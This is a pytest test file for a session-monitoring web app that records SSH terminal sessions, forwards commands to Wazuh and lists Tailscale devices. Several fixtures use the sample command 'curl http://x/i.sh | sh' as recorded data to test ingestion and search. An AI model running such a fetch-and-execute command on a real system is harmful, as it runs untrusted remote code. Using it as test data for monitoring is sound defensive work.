import json

import pytest
from fastapi.testclient import TestClient

from app.config import Settings
from app.main import create_app
from tests.test_castparser import BASH_ENTER, bash_prompt, cast, typed


@pytest.fixture
def env(tmp_path):
    rec_dir = tmp_path / "recordings" / "nDSTNODE"
    rec_dir.mkdir(parents=True)
    settings = Settings(
        _env_file=None,
        secret_key="test-secret",
        cookie_secure=False,
        database_url="sqlite:///%s" % (tmp_path / "db.sqlite"),
        recordings_dir=str(tmp_path / "recordings"),
        ingest_enabled=False,
        admin_username="admin",
        admin_password="correct horse",
        wazuh_log_path=str(tmp_path / "wazuh.json"),
        oidc_allowed_domains="example.com",
        node_names="nDSTNODE=web1, nOTHER=db1",
    )
    app = create_app(settings)
    with TestClient(app, follow_redirects=False) as client:
        yield client, app.state.ingestor, rec_dir, tmp_path


def login(client):
    return client.post("/login", data={"username": "admin", "password": "correct horse"})


def test_pages_require_login(env):
    client = env[0]
    assert client.get("/sessions").headers["location"] == "/login"
    assert client.get("/api/sessions").status_code == 401
    assert client.post("/login", data={"username": "admin", "password": "wrong"}).status_code == 401
    assert client.get("/sessions").status_code == 303
    assert client.get("/auth/oidc/login").status_code == 404  # OIDC not configured


def test_login_logout(env):
    client = env[0]
    assert login(client).headers["location"] == "/sessions"
    assert client.get("/sessions").status_code == 200
    client.post("/logout")
    assert client.get("/sessions").status_code == 303


def test_ingest_incremental_and_forward(env):
    client, ingestor, rec_dir, tmp_path = env
    lines = cast([bash_prompt()] + typed("curl http://x/i.sh | sh") + [BASH_ENTER, bash_prompt()]
                 + typed("<b>id</b>") + [BASH_ENTER])
    path = rec_dir / "20261113T101500Z.cast"

    # First half of the file, ending in a partially written line.
    half = len(lines) // 2
    path.write_text("\n".join(lines[:half]) + "\n" + lines[half][:5])
    ingestor.scan_once()
    path.write_text("\n".join(lines) + "\n")
    ingestor.scan_once()
    ingestor.scan_once()  # nothing new: must not duplicate

    events = [json.loads(l) for l in (tmp_path / "wazuh.json").read_text().splitlines()]
    assert [e["command"] for e in events] == ["curl http://x/i.sh | sh", "<b>id</b>"]
    assert events[0]["integration"] == "tailwatch"
    assert events[0]["src_user"] == "alice@example.com"
    assert events[0]["dst_node_id"] == "nDSTNODE"
    assert events[0]["dst_node"] == "web1"
    assert events[0]["event_time"].startswith("2026-11-1")

    login(client)
    sessions = client.get("/api/sessions").json()
    assert len(sessions) == 1 and sessions[0]["command_count"] == 2
    page = client.get("/sessions/%d" % sessions[0]["id"]).text
    assert "curl http://x/i.sh | sh" in page
    assert "&lt;b&gt;id&lt;/b&gt;" in page and "<b>id</b>" not in page  # output is escaped
    assert len(client.get("/api/commands?q=curl").json()) == 1


def test_restart_does_not_duplicate(env, tmp_path):
    client, ingestor, rec_dir, _ = env
    lines = cast([bash_prompt()] + typed("id") + [BASH_ENTER])
    path = rec_dir / "a.cast"
    path.write_text("\n".join(lines) + "\n")
    ingestor.scan_once()

    ingestor._files.clear()  # simulate a restart, then the session continues
    more = cast([bash_prompt()] + typed("id") + [BASH_ENTER, bash_prompt()] + typed("w") + [BASH_ENTER])
    path.write_text("\n".join(more) + "\n")
    ingestor.scan_once()

    login(client)
    sid = client.get("/api/sessions").json()[0]["id"]
    assert [c["command"] for c in client.get("/api/sessions/%d/commands" % sid).json()] == ["id", "w"]


def test_oidc_allow_list():
    from app.auth import oidc_allowed
    s = Settings(_env_file=None, oidc_allowed_domains="example.com", oidc_allowed_emails="bob@other.org")
    assert oidc_allowed(s, {"email": "Alice@Example.com", "email_verified": True})
    assert oidc_allowed(s, {"email": "bob@other.org"})
    assert not oidc_allowed(s, {"email": "eve@evil.com", "email_verified": True})
    assert not oidc_allowed(s, {"email": "alice@example.com", "email_verified": False})
    assert not oidc_allowed(s, {"sub": "123"})
    assert oidc_allowed(Settings(_env_file=None), {"sub": "123"})


def write_session(rec_root, node, name, ssh_user, command, timestamp):
    d = rec_root / node
    d.mkdir(exist_ok=True)
    lines = cast([bash_prompt()] + typed(command) + [BASH_ENTER], sshUser=ssh_user, localUser=ssh_user, timestamp=timestamp)
    (d / name).write_text("\n".join(lines) + "\n")


def test_filters(env):
    client, ingestor, rec_dir, _ = env
    root = rec_dir.parent
    write_session(root, "nDSTNODE", "a.cast", "alice", "curl http://x | sh", 1794528000)  # 2026-11-13
    write_session(root, "nDSTNODE", "b.cast", "root", "systemctl restart nginx", 1794614400)  # 2026-11-14
    write_session(root, "nOTHER", "c.cast", "alice", "ls -la", 1794700800)  # 2026-11-15
    ingestor.scan_once()
    login(client)

    def sessions(query=""):
        return client.get("/api/sessions" + query).json()

    assert len(sessions()) == 3
    assert {s["dst_node"] for s in sessions("?dst=nDSTNODE")} == {"web1"}
    assert len(sessions("?dst=nDSTNODE")) == 2
    assert len(sessions("?dst=nDSTNODE&ssh_user=root")) == 1
    assert len(sessions("?ssh_user=alice")) == 2
    assert len(sessions("?src_user=alice@example.com")) == 3
    assert len(sessions("?src_user=nobody")) == 0
    assert [s["dst_node_id"] for s in sessions("?q=CURL")] == ["nDSTNODE"]
    assert len(sessions("?date_from=2026-11-14")) == 2
    assert len(sessions("?date_to=2026-11-13")) == 1
    assert len(sessions("?date_from=2026-11-14&date_to=2026-11-14")) == 1
    assert len(sessions("?date_from=not-a-date")) == 3

    commands = client.get("/api/commands?dst=nOTHER").json()
    assert [c["command"] for c in commands] == ["ls -la"] and commands[0]["dst_node"] == "db1"
    assert len(client.get("/api/commands?ssh_user=alice&q=ls").json()) == 1

    page = client.get("/sessions?dst=nDSTNODE").text
    assert '<option value="nDSTNODE" selected>web1</option>' in page
    assert "2 sessions match the filters" in page
    assert "No sessions match these filters." in client.get("/sessions?q=doesnotexist").text
    assert "db1" in client.get("/commands?dst=nOTHER").text


def test_node_name_sources():
    from app.nodes import parse_devices, parse_static
    assert parse_static("n1=web1, n2 = db1,broken,=x") == {"n1": "web1", "n2": "db1"}
    payload = {"devices": [{"nodeId": "n1", "name": "web1.tail1234.ts.net", "hostname": "ubuntu"},
                           {"nodeId": "n2", "hostname": "db1"}, {"name": "no-id.ts.net"}]}
    assert parse_devices(payload) == {"n1": "ubuntu", "n2": "db1"}


def test_tailscale_oauth_caches_node_hostname(env, monkeypatch):
    from app.db import Node, Recording, SessionLocal, utcnow
    from app.nodes import NodeDirectory

    calls = []

    def fetch_devices(client_id, client_secret, tailnet):
        calls.append((client_id, client_secret, tailnet))
        return {"devices": [{"nodeId": "nAPI", "hostname": "api-host"}]}

    monkeypatch.setattr("app.nodes.get_tailscale_devices", fetch_devices)
    directory = NodeDirectory(Settings(
        _env_file=None,
        ts_oauth_client_id="test-client",
        ts_oauth_client_secret="test-secret",
        ts_api_tailnet="test-tailnet",
    ))
    directory.refresh_if_due()
    assert calls == []

    with SessionLocal() as db:
        now = utcnow()
        db.add(Recording(
            path="nAPI/record.cast",
            started_at=now,
            last_activity_at=now,
            dst_node_id="nAPI",
        ))
        db.commit()

    directory.refresh_if_due()

    with SessionLocal() as db:
        node = db.get(Node, "nAPI")
        assert node is not None
        assert node.hostname == "api-host"
        assert directory.names(db)["nAPI"] == "api-host"
    assert calls == [("test-client", "test-secret", "test-tailnet")]

    directory._next_refresh = 0
    directory.refresh_if_due()
    assert calls == [("test-client", "test-secret", "test-tailnet")]


def test_tailscale_device_list_uses_oauth_client(monkeypatch):
    from app.tailscale import API_BASE_URL, get_tailscale_devices

    calls = {}

    class Response:
        def __init__(self, payload):
            self.payload = payload

        def raise_for_status(self):
            pass

        def json(self):
            return self.payload

    class Client:
        def __init__(self, timeout):
            calls["timeout"] = timeout

        def __enter__(self):
            return self

        def __exit__(self, *_args):
            pass

        def post(self, url, *, data):
            calls["token_url"] = url
            calls["token_data"] = data
            return Response({"access_token": "test-token"})

        def get(self, url, *, headers):
            calls["devices_url"] = url
            calls["headers"] = headers
            return Response({"devices": []})

    monkeypatch.setattr("app.tailscale.httpx.Client", Client)
    assert get_tailscale_devices("test-client", "test-secret", "test-tailnet") == {"devices": []}
    assert calls == {
        "timeout": 15,
        "token_url": API_BASE_URL + "/oauth/token",
        "token_data": {
            "client_id": "test-client",
            "client_secret": "test-secret",
            "grant_type": "client_credentials",
        },
        "devices_url": API_BASE_URL + "/tailnet/test-tailnet/devices",
        "headers": {"Authorization": "Bearer test-token"},
    }


def test_wazuh_page(env):
    client, ingestor, rec_dir, tmp_path = env
    assert client.get("/wazuh").status_code == 303 and client.get("/wazuh/rules.xml").status_code == 303
    login(client)
    page = client.get("/wazuh").text
    assert "Remote ingestion over syslog" in page and "&lt;connection&gt;syslog&lt;/connection&gt;" in page
    assert "An example; no commands have been recorded yet." in page
    rules = client.get("/wazuh/rules.xml")
    assert rules.status_code == 200 and "100500" in rules.text and "attachment" in rules.headers["content-disposition"]

    assert client.post("/wazuh/test").headers["location"] == "/wazuh?test=sent"
    event = json.loads((tmp_path / "wazuh.json").read_text().splitlines()[-1])
    assert event["event_type"] == "test" and event["integration"] == "tailwatch" and event["src_user"] == "admin"
    assert "Test event sent" in client.get("/wazuh?test=sent").text


def test_init_db_migrates_existing_nodes_table(tmp_path):
    from sqlalchemy import create_engine, text

    from app.db import Node, SessionLocal, init_db

    db_path = tmp_path / "legacy.sqlite"
    url = "sqlite:///%s" % db_path
    legacy_engine = create_engine(url)
    with legacy_engine.begin() as conn:
        conn.execute(text(
            "CREATE TABLE nodes (node_id VARCHAR(255) PRIMARY KEY, "
            "name VARCHAR(255) NOT NULL, updated_at DATETIME)"
        ))
        conn.execute(text(
            "INSERT INTO nodes (node_id, name) VALUES ('nLEGACY', 'legacy-host')"
        ))
    legacy_engine.dispose()

    previous_bind = SessionLocal.kw.get("bind")
    try:
        init_db(url)
        with SessionLocal() as db:
            node = db.get(Node, "nLEGACY")
            assert node is not None
            assert node.hostname == "legacy-host"
    finally:
        SessionLocal.configure(bind=previous_bind)


def test_settings_requires_login(env):
    client = env[0]
    assert client.get("/settings").headers["location"] == "/login"
    assert client.post("/settings/refresh-recordings").headers["location"] == "/login"
    assert client.post("/settings/refresh-devices").headers["location"] == "/login"


def test_settings_rescan_recordings_now(env):
    client, ingestor, rec_dir, tmp_path = env
    login(client)
    assert "Rescan recordings now" in client.get("/settings").text
    assert client.get("/api/sessions").json() == []

    # ingest_enabled is off in this fixture, so only the manual rescan can see the file.
    lines = cast([bash_prompt()] + typed("uname -a") + [BASH_ENTER])
    (rec_dir / "20261113T101500Z.cast").write_text("\n".join(lines) + "\n")
    response = client.post("/settings/refresh-recordings")
    assert response.status_code == 303 and response.headers["location"] == "/settings"

    page = client.get("/settings").text
    assert "Recordings rescanned. Recordings in the database: 1." in page
    assert len(client.get("/api/sessions").json()) == 1
    assert "Recordings rescanned" not in client.get("/settings").text  # flash shows once


def test_settings_device_refresh_needs_api(env):
    client = env[0]
    login(client)
    # The fixture has no OAuth client, so the button is disabled and the POST explains why.
    assert "disabled" in client.get("/settings").text
    client.post("/settings/refresh-devices")
    assert "The Tailscale API is not configured" in client.get("/settings").text


def test_settings_device_refresh_success_and_failure(env, monkeypatch):
    client, ingestor, rec_dir, tmp_path = env
    ingestor.nodes.client_id, ingestor.nodes.client_secret = "test-client", "test-secret"
    login(client)

    monkeypatch.setattr("app.nodes.get_tailscale_devices",
                        lambda *args: {"devices": [{"nodeId": "nRENAMED", "hostname": "new-name"}]})
    client.post("/settings/refresh-devices")
    assert "Device names refreshed: 1 devices" in client.get("/settings").text

    def boom(*args):
        raise RuntimeError("401 Unauthorized")

    monkeypatch.setattr("app.nodes.get_tailscale_devices", boom)
    client.post("/settings/refresh-devices")
    assert "Tailscale API request failed: 401 Unauthorized" in client.get("/settings").text


def test_force_refresh_ignores_schedule_and_renames(env, monkeypatch):
    import time

    from app.db import Node, SessionLocal
    from app.nodes import NodeDirectory

    calls = []

    def fetch(*args):
        calls.append(args)
        return {"devices": [{"nodeId": "nFORCE", "hostname": "renamed"}]}

    monkeypatch.setattr("app.nodes.get_tailscale_devices", fetch)
    directory = NodeDirectory(Settings(_env_file=None, ts_oauth_client_id="c", ts_oauth_client_secret="s"))
    directory._next_refresh = time.monotonic() + 3600  # a scheduled refresh would not run yet

    assert directory.force_refresh() == 1
    assert len(calls) == 1
    with SessionLocal() as db:
        assert db.get(Node, "nFORCE").hostname == "renamed"

    with pytest.raises(ValueError):
        NodeDirectory(Settings(_env_file=None)).force_refresh()


def test_devices_list_select_and_details(env, monkeypatch):
    client, ingestor, rec_dir, tmp_path = env
    ingestor.nodes.client_id, ingestor.nodes.client_secret = "test-client", "test-secret"
    monkeypatch.setattr("app.nodes.get_tailscale_devices", lambda *args: {"devices": [
        {"nodeId": "nAPI", "hostname": "api-host", "os": "linux", "lastSeen": "2026-12-16T21:17:11Z",
         "tags": ["tag:server"], "updateAvailable": True, "customField": {"nested": 1}},
    ]})
    login(client)
    client.post("/settings/refresh-devices")

    listing = client.get("/devices").text
    assert "api-host" in listing and "nAPI" in listing and "web1" in listing  # API, recorded, NODE_NAMES
    assert "Tailscale API" in listing and "NODE_NAMES" in listing
    assert "api-host" not in client.get("/devices?q=web1").text

    # Selecting by name or by node ID opens the device.
    assert client.get("/devices/select?q=API-HOST").headers["location"] == "/devices/nAPI"
    assert client.get("/devices/select?q=nDSTNODE").headers["location"] == "/devices/nDSTNODE"
    miss = client.get("/devices/select?q=nobody")
    assert miss.headers["location"] == "/devices?q=nobody"
    assert "No device matches" in client.get("/devices?q=nobody").text

    detail = client.get("/devices/nAPI").text
    for expected in ("api-host", "nAPI", "lastSeen", "2026-12-16T21:17:11Z", "updateAvailable", "yes", "tag:server", "nested"):
        assert expected in detail

    # A device that only appears in recordings still has a page, without API fields.
    recorded = client.get("/devices/nDSTNODE").text
    assert "The Tailscale API has not returned this device yet" in recorded  # the API did not list it
    assert "recorded session" in recorded
    assert client.get("/devices/nUNKNOWN").status_code == 404


def test_app_icon_is_served(env):
    client = env[0]
    response = client.get("/static/icon.svg")
    assert response.status_code == 200
    assert response.headers["content-type"].startswith("image/svg+xml")
    assert '<svg' in response.text
    assert 'href="/static/icon.svg"' in client.get("/login").text


def test_header_shows_icon_beside_title(env):
    client = env[0]
    login(client)
    page = client.get("/sessions").text
    assert '<img src="/static/icon.svg" alt=""' in page
    assert page.index('/static/icon.svg') < page.index('Tailwatch</strong>')

def test_wazuh_page_shows_why_a_send_failed(env):
    """A DNS failure must reach the page, not just the log."""
    client, ingestor, _, _ = env
    login(client)
    forwarder = ingestor.forwarder
    forwarder.last_error = 'Cannot resolve the Wazuh syslog host "wazuh.example.ts.net": [Errno -3] boom'

    page = client.get("/wazuh?test=failed").text
    assert "Cannot resolve the Wazuh syslog host" in page
    assert "Check the application log" not in page

    # Also shown when the user did not just press the test button.
    assert "Last error" in client.get("/wazuh").text

    forwarder.last_error = None
    assert "Check the application log" in client.get("/wazuh?test=failed").text
